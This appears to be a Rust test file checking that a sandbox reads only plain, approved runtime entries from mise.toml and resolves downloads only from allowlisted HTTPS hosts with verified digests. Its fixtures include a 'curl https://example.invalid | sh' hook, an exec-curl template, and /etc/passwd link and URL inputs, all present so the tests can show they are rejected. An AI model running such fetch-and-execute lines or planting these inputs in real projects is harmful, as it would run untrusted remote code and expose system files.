//! Offline checks of runtime selection and resolution. No test reaches the
//! network: the sources are scripted.
use std::collections::HashMap;
use std::ffi::OsString;
use std::sync::Mutex;
use std::sync::atomic::{AtomicUsize, Ordering};

use async_trait::async_trait;
use url::Url;

use super::declare::{self, Value};
use super::resolve::{self, Digest, Failure, Fetch, Format, Permit};
use super::*;
use crate::sandbox::seed::tree::{MODE_FILE, Node, Tree};

/// Hoot's own `mise.toml`, as committed.
const HOOT: &[u8] = include_bytes!("../../../mise.toml");

fn all_sources() -> Trusted {
    Trusted {
        sources: Tool::ALL.into_iter().collect(),
        ..Trusted::default()
    }
}

fn repository(bytes: &[u8]) -> Selection {
    select(&all_sources(), Some(Baseline::trusted(Some(bytes))), &[])
}

fn reasons(selection: &Selection) -> Vec<(&str, &'static str)> {
    selection
        .rejected
        .iter()
        .map(|r| (r.tool.as_str(), r.reason.as_str()))
        .collect()
}

fn selected(selection: &Selection) -> Vec<(&'static str, String)> {
    selection
        .tools
        .iter()
        .map(|(tool, s)| (tool.name(), s.request.to_string()))
        .collect()
}

#[test]
fn hoots_own_config_selects_node_bun_and_rust() {
    let selection = repository(HOOT);
    assert_eq!(
        selected(&selection),
        [
            ("bun", "1.3.14".to_owned()),
            ("node", "24".to_owned()),
            ("rust", "stable".to_owned())
        ]
    );
    assert!(selection.rejected.is_empty(), "{:?}", selection.rejected);
    assert!(selection.excluded.is_empty());
    assert!(
        selection
            .tools
            .values()
            .all(|s| s.origin == Origin::Repository)
    );
}

#[test]
fn nothing_asked_means_the_image_runtimes() {
    for selection in [
        select(&all_sources(), None, &[]),
        select(&all_sources(), Some(Baseline::trusted(None)), &[]),
        select(&Trusted::default(), None, &[]),
    ] {
        assert_eq!(selection, Selection::default());
    }
}

#[test]
fn only_plain_tools_entries_are_read() {
    let file = br#"
min_version = "2024.1.0"
tools.python = "3.12"

[env]
NODE = "{{ exec(command='curl https://example.invalid') }}"

[tasks.build]
run = """
[tools]
node = "evil"
"""

[tools]
node = "24"          # a comment with "quotes" and [brackets]
'bun' = '1.3.14'
"npm:prettier" = "3"
"ubi:cli/cli" = "latest"
"core:node" = "20"
rust = { version = "stable", components = "clippy" }
go = ["1.22", "1.23"]
deno = "{{ env.DENO }}"
zig = "$ZIG"
python = "path:/opt/python"
ruby = "3\u002e3"

[tools.java]
version = "21"

[hooks]
enter = "curl https://example.invalid | sh"

[plugins]
node = "https://example.invalid/plugin.git"

[settings]
experimental = true

[[alias]]
x = "y"
"#;
    let selection = repository(file);
    assert_eq!(
        selected(&selection),
        [("bun", "1.3.14".to_owned()), ("node", "24".to_owned())]
    );
    assert_eq!(
        reasons(&selection),
        [
            ("python", "duplicate"),
            ("npm:prettier", "custom_backend"),
            ("ubi:cli/cli", "custom_backend"),
            ("core:node", "custom_backend"),
            ("rust", "tool_options"),
            ("go", "not_approved"),
            ("deno", "not_approved"),
            ("zig", "not_approved"),
            ("ruby", "not_approved"),
            ("java", "not_approved"),
        ]
    );
    assert_eq!(
        selection.excluded,
        [
            "alias",
            "env",
            "hooks",
            "min_version",
            "plugins",
            "settings",
            "tasks"
        ]
    );
}

#[test]
fn approved_tools_report_why_a_value_is_not_a_version() {
    let cases: [(&[u8], &str); 9] = [
        (b"[tools]\nnode = { version = \"24\" }\n", "tool_options"),
        (b"[tools]\nnode = [\"20\", \"22\"]\n", "tool_options"),
        (b"[tools.node]\nversion = \"24\"\n", "tool_options"),
        (b"[tools]\nnode.version = \"24\"\n", "tool_options"),
        (b"[tools]\nnode = \"{{ env.NODE }}\"\n", "template"),
        (b"[tools]\nnode = \"${NODE}\"\n", "environment_expansion"),
        (
            b"[tools]\nnode = \"path:/opt/node\"\n",
            "unsupported_version",
        ),
        (b"[tools]\nnode = \"2\\u0034\"\n", "unsupported_version"),
        (b"tools.node = \"24\"\n", "unsupported_syntax"),
    ];
    for (file, reason) in cases {
        let selection = repository(file);
        assert!(
            selection.tools.is_empty(),
            "{:?}",
            String::from_utf8_lossy(file)
        );
        assert_eq!(
            reasons(&selection),
            [("node", reason)],
            "{}",
            String::from_utf8_lossy(file)
        );
    }
    // A tool table with several sub-tables is one rejection.
    let tables = repository(b"[tools.node.a]\nx = 1\n[tools.node.b]\ny = 2\n");
    assert_eq!(reasons(&tables), [("node", "tool_options")]);
    // Named twice, the tool is rejected whole rather than one entry winning.
    let twice = repository(b"[tools]\nnode = \"24\"\n[tools.node]\nversion = \"22\"\n");
    assert!(twice.tools.is_empty());
    assert_eq!(reasons(&twice), [("node", "duplicate")]);
}

#[test]
fn a_file_that_cannot_be_split_safely_is_refused_whole() {
    let cases: [(&[u8], Unreadable); 9] = [
        (b"[tools]\nnode = \"24\n", Unreadable::Malformed),
        (
            b"[tools]\nnode = \"24\"\n[tools]\nbun = \"1\"\n",
            Unreadable::Malformed,
        ),
        (
            b"[tasks.x]\nrun = '''\nnever closed\n",
            Unreadable::Malformed,
        ),
        (b"[tools\nnode = \"24\"\n", Unreadable::Malformed),
        (b"[tools]\nnode\n", Unreadable::Malformed),
        (b"[tools]\nnode = [\"24\"\n", Unreadable::Malformed),
        (b"[tools]\nnode = \"24\"]\n", Unreadable::Malformed),
        (b"[tools]\nnode = \"\xff\"\n", Unreadable::NotText),
        (b"[tools]\nnode = \"2\x004\"\n", Unreadable::NotText),
    ];
    for (file, unreadable) in cases {
        let selection = repository(file);
        assert_eq!(
            selection.unreadable,
            Some(unreadable),
            "{}",
            String::from_utf8_lossy(file)
        );
        assert!(selection.tools.is_empty());
    }
    let large = vec![b'#'; declare::MAX_BYTES + 1];
    assert_eq!(repository(&large).unreadable, Some(Unreadable::TooLarge));
    let many = (0..=declare::MAX_ENTRIES)
        .map(|n| format!("tool{n} = \"1\"\n"))
        .collect::<String>();
    assert_eq!(
        repository(format!("[tools]\n{many}").as_bytes()).unreadable,
        Some(Unreadable::TooManyTools)
    );
}

#[test]
fn the_reader_keeps_strings_comments_and_brackets_apart() {
    let file = declare::read(
        b"# [tools]\n[tasks.a]\nrun = [\n  \"echo [tools]\", # ]\n  'node = \"1\"',\n]\nnote = \"\"\"x\"\"\"\"\"\n[tools] # the real table\nnode = \"22\" # \"23\"\n",
    )
    .unwrap();
    assert_eq!(
        file.entries,
        [declare::Entry {
            name: "node".into(),
            value: Value::Text("22".into())
        }]
    );
    assert_eq!(file.excluded.into_iter().collect::<Vec<_>>(), ["tasks"]);
}

#[test]
fn each_tool_takes_its_own_version_grammar() {
    use Request::*;
    let ok = [
        (Tool::Node, "24", Prefix(vec![24])),
        (Tool::Node, "24.1", Prefix(vec![24, 1])),
        (Tool::Node, "24.11.0", Exact(Version(24, 11, 0))),
        (Tool::Node, "lts", Lts),
        (Tool::Node, "latest", Latest),
        (Tool::Bun, "1.3.14", Exact(Version(1, 3, 14))),
        (Tool::Bun, "1", Prefix(vec![1])),
        (Tool::Rust, "stable", Stable),
        (Tool::Rust, "latest", Stable),
        (Tool::Rust, "1.85", Prefix(vec![1, 85])),
        (Tool::Rust, "1.85.1", Exact(Version(1, 85, 1))),
    ];
    for (tool, text, request) in ok {
        assert_eq!(Request::parse(tool, text), Ok(request), "{tool:?} {text}");
    }
    for (tool, text) in [
        (Tool::Node, "v24"),
        (Tool::Node, "^24"),
        (Tool::Node, ">=20"),
        (Tool::Node, "24.x"),
        (Tool::Node, "024"),
        (Tool::Node, "24.1.0.1"),
        (Tool::Node, "stable"),
        (Tool::Node, "lts/iron"),
        (Tool::Node, "ref:main"),
        (Tool::Node, "sub-1:latest"),
        (Tool::Node, ""),
        (Tool::Bun, "lts"),
        (Tool::Bun, "1.3.14-canary"),
        (Tool::Rust, "1"),
        (Tool::Rust, "nightly"),
        (Tool::Rust, "lts"),
    ] {
        assert_eq!(
            Request::parse(tool, text),
            Err(Reason::UnsupportedVersion),
            "{tool:?} {text}"
        );
    }
}

fn env(pairs: &[(&str, &str)]) -> impl Fn(&str) -> Option<OsString> {
    let pairs = pairs
        .iter()
        .map(|(k, v)| (k.to_string(), OsString::from(v)))
        .collect::<HashMap<_, _>>();
    move |name| pairs.get(name).cloned()
}

#[test]
fn downloads_need_the_operator_to_approve_a_source() {
    assert_eq!(Trusted::from_env(env(&[])), Ok(Trusted::default()));
    // Without an approved source, a repository's tools are not selected.
    let selection = select(
        &Trusted::default(),
        Some(Baseline::trusted(Some(HOOT))),
        &[],
    );
    assert!(selection.tools.is_empty());
    assert_eq!(
        reasons(&selection),
        [
            ("rust", "not_approved"),
            ("node", "not_approved"),
            ("bun", "not_approved")
        ]
    );

    let trusted = Trusted::from_env(env(&[
        ("HOOT_SANDBOX_TOOL_SOURCES", "node, rust"),
        ("HOOT_SANDBOX_TOOLS_DEFAULT", "node@24"),
        ("HOOT_SANDBOX_TOOLS_START", "node@22,node@lts rust@*"),
    ]))
    .unwrap();
    assert_eq!(trusted.sources, [Tool::Node, Tool::Rust].into());
    assert_eq!(trusted.default, [(Tool::Node, Request::Prefix(vec![24]))]);
    assert_eq!(trusted.start.len(), 3);

    for (name, value) in [
        ("HOOT_SANDBOX_TOOL_SOURCES", "python"),
        ("HOOT_SANDBOX_TOOL_SOURCES", "npm:left-pad"),
        ("HOOT_SANDBOX_TOOLS_DEFAULT", "bun@1.3.14"),
        ("HOOT_SANDBOX_TOOLS_DEFAULT", "node"),
        ("HOOT_SANDBOX_TOOLS_DEFAULT", "node@*"),
        ("HOOT_SANDBOX_TOOLS_DEFAULT", "node@24 node@22"),
        ("HOOT_SANDBOX_TOOLS_START", "node@^24"),
    ] {
        let mut pairs = vec![(name, value)];
        if name != "HOOT_SANDBOX_TOOL_SOURCES" {
            pairs.push(("HOOT_SANDBOX_TOOL_SOURCES", "node,rust"));
        }
        assert_eq!(
            Trusted::from_env(env(&pairs)),
            Err(Invalid(name)),
            "{name}={value}"
        );
    }
}

#[test]
fn inputs_apply_in_order_and_start_requests_need_the_allowlist() {
    let trusted = Trusted::from_env(env(&[
        ("HOOT_SANDBOX_TOOL_SOURCES", "node,bun,rust"),
        ("HOOT_SANDBOX_TOOLS_DEFAULT", "node@22 rust@stable"),
        ("HOOT_SANDBOX_TOOLS_START", "node@24 bun@*"),
    ]))
    .unwrap();
    let start = |pairs: &[(&str, &str)]| {
        pairs
            .iter()
            .map(|(a, b)| (a.to_string(), b.to_string()))
            .collect::<Vec<_>>()
    };

    let defaults = select(&trusted, None, &[]);
    assert_eq!(
        selected(&defaults),
        [("node", "22".to_owned()), ("rust", "stable".to_owned())]
    );

    let scratch = select(
        &trusted,
        None,
        &start(&[
            ("node", "24"),
            ("bun", "1.3"),
            ("rust", "1.85"),
            ("node", "lts"),
            ("npm:x", "1"),
        ]),
    );
    assert_eq!(
        selected(&scratch),
        [
            ("bun", "1.3".to_owned()),
            ("node", "24".to_owned()),
            ("rust", "stable".to_owned())
        ]
    );
    assert_eq!(scratch.tools[&Tool::Node].origin, Origin::Start);
    assert_eq!(scratch.tools[&Tool::Rust].origin, Origin::Installation);
    assert_eq!(
        reasons(&scratch),
        [
            ("rust", "not_allowlisted"),
            ("node", "not_allowlisted"),
            ("npm:x", "custom_backend")
        ]
    );

    // With a repository, its pinned file decides and start requests are not
    // honored.
    let repo = select(
        &trusted,
        Some(Baseline::trusted(Some(b"[tools]\nnode = \"20\"\n"))),
        &start(&[("node", "24")]),
    );
    assert_eq!(
        selected(&repo),
        [("node", "20".to_owned()), ("rust", "stable".to_owned())]
    );
    assert_eq!(repo.tools[&Tool::Node].origin, Origin::Repository);
    assert_eq!(reasons(&repo), [("node", "repository_selects")]);

    // A name that is not plain text is never repeated back.
    let odd = select(&trusted, None, &start(&[("no de\n", "1")]));
    assert_eq!(reasons(&odd), [("(unnamed)", "not_approved")]);
}

#[test]
fn the_baseline_file_must_match_the_seeded_manifest() {
    let mut tree = Tree::default();
    assert!(matches!(
        Baseline::from_tree(&tree, &tree.manifest()),
        Ok(Baseline(None))
    ));
    tree.nodes.insert(
        MISE_TOML.into(),
        Node::File {
            executable: false,
            content: HOOT.to_vec(),
        },
    );
    let manifest = tree.manifest();
    assert_eq!(manifest.get(MISE_TOML).unwrap().mode, MODE_FILE);
    assert!(matches!(
        Baseline::from_tree(&tree, &manifest),
        Ok(Baseline(Some(bytes))) if bytes == HOOT
    ));

    // A tree that differs from the binding's manifest is not read.
    let mut changed = tree.clone();
    changed.nodes.insert(
        MISE_TOML.into(),
        Node::File {
            executable: false,
            content: b"[tools]\nnode = \"20\"\n".to_vec(),
        },
    );
    assert_eq!(
        Baseline::from_tree(&changed, &manifest).err(),
        Some(Unreadable::Mismatch)
    );
    assert_eq!(
        Baseline::from_tree(&tree, &Tree::default().manifest()).err(),
        Some(Unreadable::Mismatch)
    );

    // A link is never followed.
    let mut link = Tree::default();
    link.nodes.insert(
        MISE_TOML.into(),
        Node::Link {
            target: "/etc/passwd".into(),
        },
    );
    assert_eq!(
        Baseline::from_tree(&link, &link.manifest()).err(),
        Some(Unreadable::NotAFile)
    );
    // Only the root file counts.
    let mut nested = Tree::default();
    nested.nodes.insert(
        "sub/mise.toml".into(),
        Node::File {
            executable: false,
            content: HOOT.to_vec(),
        },
    );
    assert!(matches!(
        Baseline::from_tree(&nested, &nested.manifest()),
        Ok(Baseline(None))
    ));
}

/// Scripted sources. Each URL answers once per call with its script.
#[derive(Default)]
struct Sources {
    answers: HashMap<String, Result<Vec<u8>, Failure>>,
    asked: Mutex<Vec<(String, Format)>>,
    /// URLs whose request never completes.
    hang: Vec<String>,
}

impl Sources {
    fn with(mut self, url: &str, answer: Result<&[u8], Failure>) -> Self {
        self.answers.insert(url.into(), answer.map(<[u8]>::to_vec));
        self
    }

    fn asked(&self) -> Vec<String> {
        self.asked
            .lock()
            .unwrap()
            .iter()
            .map(|(url, _)| url.clone())
            .collect()
    }
}

#[async_trait]
impl Fetch for Sources {
    async fn get(&self, url: &Url, format: Format, limit: usize) -> Result<Vec<u8>, Failure> {
        self.asked.lock().unwrap().push((url.to_string(), format));
        if self.hang.contains(&url.to_string()) {
            std::future::pending::<()>().await;
        }
        let answer = self
            .answers
            .get(url.as_str())
            .cloned()
            .unwrap_or(Err(Failure::Missing))?;
        if answer.len() > limit {
            return Err(Failure::TooLarge);
        }
        Ok(answer)
    }
}

/// A permit that allows the first `allowed` requests.
struct Allow {
    allowed: usize,
    asked: AtomicUsize,
    revoke: bool,
}

impl Allow {
    fn always() -> Self {
        Self::first(usize::MAX)
    }

    fn first(allowed: usize) -> Self {
        Self {
            allowed,
            asked: AtomicUsize::new(0),
            revoke: false,
        }
    }
}

#[async_trait]
impl Permit for Allow {
    async fn allow(&self) -> bool {
        self.asked.fetch_add(1, Ordering::SeqCst) < self.allowed
    }

    async fn revoked(&self) {
        if self.revoke {
            tokio::task::yield_now().await;
        } else {
            std::future::pending::<()>().await;
        }
    }
}

const NODE_INDEX: &str = "https://nodejs.org/dist/index.json";
const BUN: &str = "https://registry.npmjs.org/@oven%2fbun-linux-x64";
const RUST_STABLE: &str = "https://static.rust-lang.org/dist/channel-rust-stable.toml";

const NODE_INDEX_JSON: &[u8] = br#"[
  {"version": "v25.2.0", "lts": false, "files": ["linux-x64", "osx-arm64-tar"]},
  {"version": "v24.24.0", "lts": "Krypton", "files": ["linux-arm64", "linux-x64"]},
  {"version": "v24.25.0", "lts": "Krypton", "files": ["win-x64-zip"]},
  {"version": "v24.9.1", "lts": false, "files": ["linux-x64"]},
  {"version": "v22.21.0", "lts": "Jod", "files": ["linux-x64"]},
  {"version": "not-a-version", "lts": false, "files": ["linux-x64"]}
]"#;

fn node_sums(version: &str, hex: &str) -> Vec<u8> {
    format!(
        "{}  node-v{version}-darwin-arm64.tar.gz\n{hex}  node-v{version}-linux-x64.tar.xz\n{hex}  node-v{version}-linux-x64.tar.xz.evil\n",
        "1".repeat(64)
    )
    .into_bytes()
}

/// The SHA-512 of nothing, as npm writes an integrity and as hex.
const EMPTY_SHA512_B64: &str =
    "z4PhNX7vuL3xVChQ1m2AB9Yg5AULVxXcg/SpIdNs6c5H0NE8XYXysP+DGNKHfuwvY7kxvUdBeoGlODJ6+SfaPg==";
const EMPTY_SHA512_HEX: &str = "cf83e1357eefb8bdf1542850d66d8007d620e4050b5715dc83f4a921d36ce9ce47d0d13c5d85f2b0ff8318d2877eec2f63b931bd47417a81a538327af927da3e";

fn bun_document(tarball_1_3_14: &str) -> Vec<u8> {
    let release = |version: &str, tarball: &str| {
        format!(
            r#""{version}": {{"name": "@oven/bun-linux-x64", "version": "{version}", "dist": {{"integrity": "sha512-{EMPTY_SHA512_B64}", "shasum": "x", "tarball": "{tarball}"}}}}"#
        )
    };
    let url =
        |v: &str| format!("https://registry.npmjs.org/@oven/bun-linux-x64/-/bun-linux-x64-{v}.tgz");
    format!(
        r#"{{"name": "@oven/bun-linux-x64", "dist-tags": {{"latest": "1.5.0", "canary": "1.5.1-canary.1"}}, "versions": {{{}, {}, {}, {}}}}}"#,
        release("1.3.14", tarball_1_3_14),
        release("1.3.9", &url("1.3.9")),
        release("1.5.0", &url("1.5.0")),
        release("1.5.1-canary.1", &url("1.5.1-canary.1")),
    )
    .into_bytes()
}

fn rust_channel(version: &str, available: bool, url: &str) -> Vec<u8> {
    format!(
        r#"manifest-version = "2"
date = "2026-12-24"
[pkg.cargo]
version = "0.102.0 (aaaaaaaaa 2026-12-01)"
[pkg.rust]
version = "{version} (4fe83d837 2026-12-22)"
git_commit_hash = "4fe83d837d4fb63f0c49e9bf5c74ea07cb8ced25"
[pkg.rust.target.aarch64-unknown-linux-gnu]
available = true
xz_url = "https://static.rust-lang.org/dist/2026-12-24/rust-{version}-aarch64-unknown-linux-gnu.tar.xz"
xz_hash = "{b}"
[pkg.rust.target.x86_64-unknown-linux-gnu]
available = {available}
url = "https://static.rust-lang.org/dist/2026-12-24/rust-{version}-x86_64-unknown-linux-gnu.tar.gz"
hash = "{c}"
xz_url = "{url}"
xz_hash = "{a}"
"#,
        a = "a".repeat(64),
        b = "b".repeat(64),
        c = "c".repeat(64),
    )
    .into_bytes()
}

fn rust_url(version: &str) -> String {
    format!(
        "https://static.rust-lang.org/dist/2026-12-24/rust-{version}-x86_64-unknown-linux-gnu.tar.xz"
    )
}

fn hoot_sources() -> Sources {
    Sources::default()
        .with(NODE_INDEX, Ok(NODE_INDEX_JSON))
        .with(
            "https://nodejs.org/dist/v24.24.0/SHASUMS256.txt",
            Ok(&node_sums("24.24.0", &"d".repeat(64))),
        )
        .with(
            BUN,
            Ok(&bun_document(
                "https://registry.npmjs.org/@oven/bun-linux-x64/-/bun-linux-x64-1.3.14.tgz",
            )),
        )
        .with(
            RUST_STABLE,
            Ok(&rust_channel("1.101.0", true, &rust_url("1.101.0"))),
        )
}

#[tokio::test]
async fn hoots_own_config_resolves_to_exact_versions_and_digests() {
    let sources = hoot_sources();
    let permit = Allow::always();
    let plan = resolve::resolve(repository(HOOT), &sources, &permit).await;
    assert!(plan.rejected.is_empty(), "{:?}", plan.rejected);
    let by_tool = plan
        .runtimes
        .iter()
        .map(|r| (r.tool, r))
        .collect::<HashMap<_, _>>();

    let node = by_tool[&Tool::Node];
    assert_eq!(node.version, "24.24.0");
    assert_eq!(node.platform, "linux-x64");
    assert_eq!(
        node.url,
        "https://nodejs.org/dist/v24.24.0/node-v24.24.0-linux-x64.tar.xz"
    );
    assert_eq!(node.digest, Digest::Sha256("d".repeat(64)));
    assert_eq!(node.origin, Origin::Repository);

    let bun = by_tool[&Tool::Bun];
    assert_eq!(bun.version, "1.3.14");
    assert_eq!(
        bun.url,
        "https://registry.npmjs.org/@oven/bun-linux-x64/-/bun-linux-x64-1.3.14.tgz"
    );
    assert_eq!(bun.digest, Digest::Sha512(EMPTY_SHA512_HEX.into()));

    let rust = by_tool[&Tool::Rust];
    assert_eq!(rust.version, "1.101.0");
    assert_eq!(rust.url, rust_url("1.101.0"));
    assert_eq!(rust.digest, Digest::Sha256("a".repeat(64)));

    // One audited permission per request, and nothing but the sources.
    let asked = sources.asked();
    assert_eq!(permit.asked.load(Ordering::SeqCst), asked.len());
    assert_eq!(asked.len(), 4);
    assert!(asked.iter().all(|url| {
        let url = Url::parse(url).unwrap();
        resolve::approved(&url)
    }));
    let formats = sources.asked.lock().unwrap().clone();
    assert!(formats.contains(&(BUN.into(), Format::NpmAbbreviated)));
    assert!(formats.contains(&(NODE_INDEX.into(), Format::Json)));
}

async fn resolve_one(
    tool: Tool,
    request: &str,
    sources: &Sources,
) -> Result<resolve::Resolved, Reason> {
    let mut selection = Selection::default();
    selection.tools.insert(
        tool,
        Selected {
            request: Request::parse(tool, request).unwrap(),
            origin: Origin::Start,
        },
    );
    let mut plan = resolve::resolve(selection, sources, &Allow::always()).await;
    match (plan.runtimes.pop(), plan.rejected.pop()) {
        (Some(resolved), None) => Ok(resolved),
        (None, Some(rejected)) => Err(rejected.reason),
        other => panic!("{other:?}"),
    }
}

#[tokio::test]
async fn node_picks_the_newest_matching_linux_build() {
    let sums = |v: &str| {
        (
            format!("https://nodejs.org/dist/v{v}/SHASUMS256.txt"),
            node_sums(v, &"e".repeat(64)),
        )
    };
    let mut sources = Sources::default().with(NODE_INDEX, Ok(NODE_INDEX_JSON));
    for v in ["25.2.0", "24.24.0", "24.9.1", "22.21.0"] {
        let (url, body) = sums(v);
        sources = sources.with(&url, Ok(&body));
    }
    for (request, version) in [
        ("latest", "25.2.0"),
        ("lts", "24.24.0"),
        ("24", "24.24.0"),
        ("24.9", "24.9.1"),
        ("22.21.0", "22.21.0"),
    ] {
        let resolved = resolve_one(Tool::Node, request, &sources).await.unwrap();
        assert_eq!(resolved.version, version, "{request}");
    }
    // 24.25.0 has no linux-x64 build, and 23 has no release at all.
    assert_eq!(
        resolve_one(Tool::Node, "24.25.0", &sources).await.err(),
        Some(Reason::Unavailable)
    );
    assert_eq!(
        resolve_one(Tool::Node, "23", &sources).await.err(),
        Some(Reason::Unavailable)
    );

    // A checksum list without the exact file is unreadable, not trusted.
    let missing = Sources::default()
        .with(NODE_INDEX, Ok(NODE_INDEX_JSON))
        .with(
            "https://nodejs.org/dist/v24.24.0/SHASUMS256.txt",
            Ok(b"not-a-digest  node-v24.24.0-linux-x64.tar.xz\n"),
        );
    assert_eq!(
        resolve_one(Tool::Node, "24", &missing).await.err(),
        Some(Reason::SourceUnreadable)
    );
}

#[tokio::test]
async fn bun_needs_the_registry_tarball_and_its_sha512() {
    let sources = hoot_sources();
    assert_eq!(
        resolve_one(Tool::Bun, "latest", &sources)
            .await
            .unwrap()
            .version,
        "1.5.0"
    );
    assert_eq!(
        resolve_one(Tool::Bun, "1.3", &sources)
            .await
            .unwrap()
            .version,
        "1.3.14"
    );
    assert_eq!(
        resolve_one(Tool::Bun, "1", &sources).await.unwrap().version,
        "1.5.0"
    );
    assert_eq!(
        resolve_one(Tool::Bun, "1.4", &sources).await.err(),
        Some(Reason::Unavailable)
    );

    // A tarball anywhere but the registry's own place for that version is
    // refused, so the index cannot point the download elsewhere.
    for tarball in [
        "https://example.invalid/bun-linux-x64-1.3.14.tgz",
        "https://registry.npmjs.org/@evil/bun-linux-x64/-/bun-linux-x64-1.3.14.tgz",
        "https://registry.npmjs.org/@oven/bun-linux-x64/-/bun-linux-x64-1.3.9.tgz",
        "http://registry.npmjs.org/@oven/bun-linux-x64/-/bun-linux-x64-1.3.14.tgz",
    ] {
        let altered = Sources::default().with(BUN, Ok(&bun_document(tarball)));
        assert_eq!(
            resolve_one(Tool::Bun, "1.3.14", &altered).await.err(),
            Some(Reason::SourceUnreadable),
            "{tarball}"
        );
    }
    let document = String::from_utf8(bun_document(
        "https://registry.npmjs.org/@oven/bun-linux-x64/-/bun-linux-x64-1.3.14.tgz",
    ))
    .unwrap()
    .replace(&format!("sha512-{EMPTY_SHA512_B64}"), "sha1-abc");
    let weak = Sources::default().with(BUN, Ok(document.as_bytes()));
    assert_eq!(
        resolve_one(Tool::Bun, "1.3.14", &weak).await.err(),
        Some(Reason::SourceUnreadable)
    );
}

#[tokio::test]
async fn rust_reads_its_channel_manifest() {
    let channel = |name: &str, version: &str, available: bool, url: &str| {
        (
            format!("https://static.rust-lang.org/dist/channel-rust-{name}.toml"),
            rust_channel(version, available, url),
        )
    };
    let mut sources = Sources::default();
    for (name, version, available, url) in [
        ("1.85", "1.85.1", true, rust_url("1.85.1")),
        ("1.84.0", "1.84.0", true, rust_url("1.84.0")),
        ("1.83", "1.82.0", true, rust_url("1.82.0")),
        ("1.81", "1.81.0", false, rust_url("1.81.0")),
        (
            "1.80",
            "1.80.0",
            true,
            "https://static.rust-lang.org/dist/../rust-1.80.0-x86_64-unknown-linux-gnu.tar.xz"
                .to_owned(),
        ),
        (
            "1.79",
            "1.79.0",
            true,
            "https://example.invalid/dist/rust-1.79.0-x86_64-unknown-linux-gnu.tar.xz".to_owned(),
        ),
        ("1.78", "1.78.0", true, rust_url("1.77.0")),
    ] {
        let (url, body) = channel(name, version, available, &url);
        sources = sources.with(&url, Ok(&body));
    }
    assert_eq!(
        resolve_one(Tool::Rust, "1.85", &sources)
            .await
            .unwrap()
            .version,
        "1.85.1"
    );
    assert_eq!(
        resolve_one(Tool::Rust, "1.84.0", &sources)
            .await
            .unwrap()
            .version,
        "1.84.0"
    );
    for (request, reason) in [
        // The channel names another release than the one asked for.
        ("1.83", Reason::SourceUnreadable),
        ("1.81", Reason::Unavailable),
        ("1.80", Reason::SourceUnreadable),
        ("1.79", Reason::SourceUnreadable),
        ("1.78", Reason::SourceUnreadable),
        // No such channel.
        ("1.70", Reason::Unavailable),
    ] {
        assert_eq!(
            resolve_one(Tool::Rust, request, &sources).await.err(),
            Some(reason),
            "{request}"
        );
    }
}

#[tokio::test]
async fn failures_are_reported_with_fixed_reasons() {
    for (failure, reason) in [
        (Failure::Redirect, Reason::SourceRedirect),
        (Failure::Refused, Reason::SourceRefused),
        (Failure::TooLarge, Reason::SourceTooLarge),
        (Failure::Failed, Reason::SourceFailed),
        (Failure::Missing, Reason::Unavailable),
    ] {
        let sources = Sources::default().with(NODE_INDEX, Err(failure));
        assert_eq!(
            resolve_one(Tool::Node, "24", &sources).await.err(),
            Some(reason)
        );
    }
    let garbage = Sources::default().with(NODE_INDEX, Ok(b"<html>"));
    assert_eq!(
        resolve_one(Tool::Node, "24", &garbage).await.err(),
        Some(Reason::SourceUnreadable)
    );
}

#[tokio::test(start_paused = true)]
async fn a_hung_source_times_out() {
    let mut sources = Sources::default();
    sources.hang.push(NODE_INDEX.into());
    assert_eq!(
        resolve_one(Tool::Node, "24", &sources).await.err(),
        Some(Reason::SourceFailed)
    );
}

#[tokio::test]
async fn a_revoked_permit_stops_this_tool_and_every_later_one() {
    // The permit allows one request: bun's, the first tool. node's index is
    // refused, and rust is never asked for.
    let sources = hoot_sources();
    let permit = Allow::first(1);
    let plan = resolve::resolve(repository(HOOT), &sources, &permit).await;
    assert_eq!(
        plan.runtimes.iter().map(|r| r.tool).collect::<Vec<_>>(),
        [Tool::Bun]
    );
    assert_eq!(
        plan.rejected
            .iter()
            .map(|r| (r.tool.as_str(), r.reason))
            .collect::<Vec<_>>(),
        [("node", Reason::Revoked), ("rust", Reason::Revoked)]
    );
    assert_eq!(sources.asked(), [BUN]);
    assert_eq!(permit.asked.load(Ordering::SeqCst), 2);

    // A revocation during a request stops it.
    let mut hung = hoot_sources();
    hung.hang.push(BUN.into());
    let permit = Allow {
        revoke: true,
        ..Allow::always()
    };
    let plan = resolve::resolve(repository(HOOT), &hung, &permit).await;
    assert!(plan.runtimes.is_empty());
    assert!(plan.rejected.iter().all(|r| r.reason == Reason::Revoked));
}

#[tokio::test]
async fn only_approved_https_hosts_are_reached() {
    for url in [
        "https://nodejs.org/dist/index.json",
        "https://registry.npmjs.org/@oven%2fbun-linux-x64",
        "https://static.rust-lang.org/dist/channel-rust-stable.toml",
    ] {
        assert!(resolve::approved(&Url::parse(url).unwrap()), "{url}");
    }
    for url in [
        "http://nodejs.org/dist/index.json",
        "https://nodejs.org:8443/dist/index.json",
        "https://user@nodejs.org/dist/index.json",
        "https://nodejs.org/dist/index.json#x",
        "https://nodejs.org.example.invalid/dist/index.json",
        "https://example.invalid/",
        "https://127.0.0.1/",
        "file:///etc/passwd",
    ] {
        let url = Url::parse(url).unwrap();
        assert!(!resolve::approved(&url), "{url}");
        // The production fetcher refuses before it sends anything.
        let egress = resolve::Egress::for_test();
        assert_eq!(
            egress.get(&url, Format::Json, 1024).await,
            Err(Failure::Refused),
            "{url}"
        );
    }
}

#[test]
fn a_plan_is_safe_to_show_and_carries_no_input_text() {
    let selection = repository(
        b"[env]\nSECRET = \"value\"\n[tools]\n\"npm:secret-package\" = \"1\"\nnode = \"24\"\n",
    );
    let shown = serde_json::to_string(&selection).unwrap();
    assert!(
        !shown.contains("value") && !shown.contains("SECRET"),
        "{shown}"
    );
    assert!(shown.contains("\"reason\":\"custom_backend\""), "{shown}");
    assert!(shown.contains("\"excluded\":[\"env\"]"), "{shown}");
}
